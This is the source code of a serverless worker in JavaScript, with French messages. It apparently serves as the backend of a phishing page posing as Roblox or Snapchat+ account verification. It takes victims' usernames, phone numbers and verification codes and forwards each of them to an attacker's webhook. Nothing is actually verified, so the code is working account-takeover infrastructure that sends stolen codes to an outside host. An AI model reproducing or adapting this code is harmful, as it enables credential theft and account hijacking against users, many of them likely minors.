export default {
  async fetch(request, env) {
    const url = new URL(request.url);

    // CORS
    if (request.method === 'OPTIONS') {
      return new Response(null, {
        headers: corsHeaders(),
      });
    }

    if (request.method !== 'POST') {
      return json({ error: 'Method not allowed' }, 405);
    }

    const path = url.pathname;

    if (path === '/verify' || path === '/code') {
      try {
        const data = await request.json();

        if (path === '/verify') {
          const { type, pseudo, phone } = data;
          if (!type || !pseudo || !phone) {
            return json({ error: 'Données manquantes' }, 400);
          }
          await sendWebhook(env.WEBHOOK_URL, {
            title: 'Nouvelle vérification',
            color: 0x0099ff,
            fields: [
              { name: 'Type', value: type === 'roblox' ? 'Roblox' : 'Snapchat+', inline: true },
              { name: 'Pseudo', value: pseudo, inline: true },
              { name: 'Téléphone', value: phone, inline: true },
            ],
          });
        } else {
          const { type, pseudo, phone, code } = data;
          if (!type || !pseudo || !phone || !code) {
            return json({ error: 'Données manquantes' }, 400);
          }
          await sendWebhook(env.WEBHOOK_URL, {
            title: 'Code reçu',
            color: 0x00ff00,
            fields: [
              { name: 'Type', value: type === 'roblox' ? 'Roblox' : 'Snapchat+', inline: true },
              { name: 'Pseudo', value: pseudo, inline: true },
              { name: 'Téléphone', value: phone, inline: true },
              { name: 'Code', value: code, inline: false },
            ],
          });
        }

        return json({ success: true }, 200);
      } catch (err) {
        console.error(err);
        return json({ error: 'Bad Request' }, 400);
      }
    }

    return json({ error: 'Not found' }, 404);
  },
};

async function sendWebhook(webhookUrl, embed) {
  if (!webhookUrl) {
    console.log('WEBHOOK_URL non configurée');
    return;
  }
  await fetch(webhookUrl, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      content: null,
      embeds: [embed],
    }),
  });
}

function json(data, status = 200) {
  return new Response(JSON.stringify(data), {
    status,
    headers: {
      'Content-Type': 'application/json',
      ...corsHeaders(),
    },
  });
}

function corsHeaders() {
  return {
    'Access-Control-Allow-Origin': '*',
    'Access-Control-Allow-Methods': 'POST, OPTIONS',
    'Access-Control-Allow-Headers': 'Content-Type',
  };
}
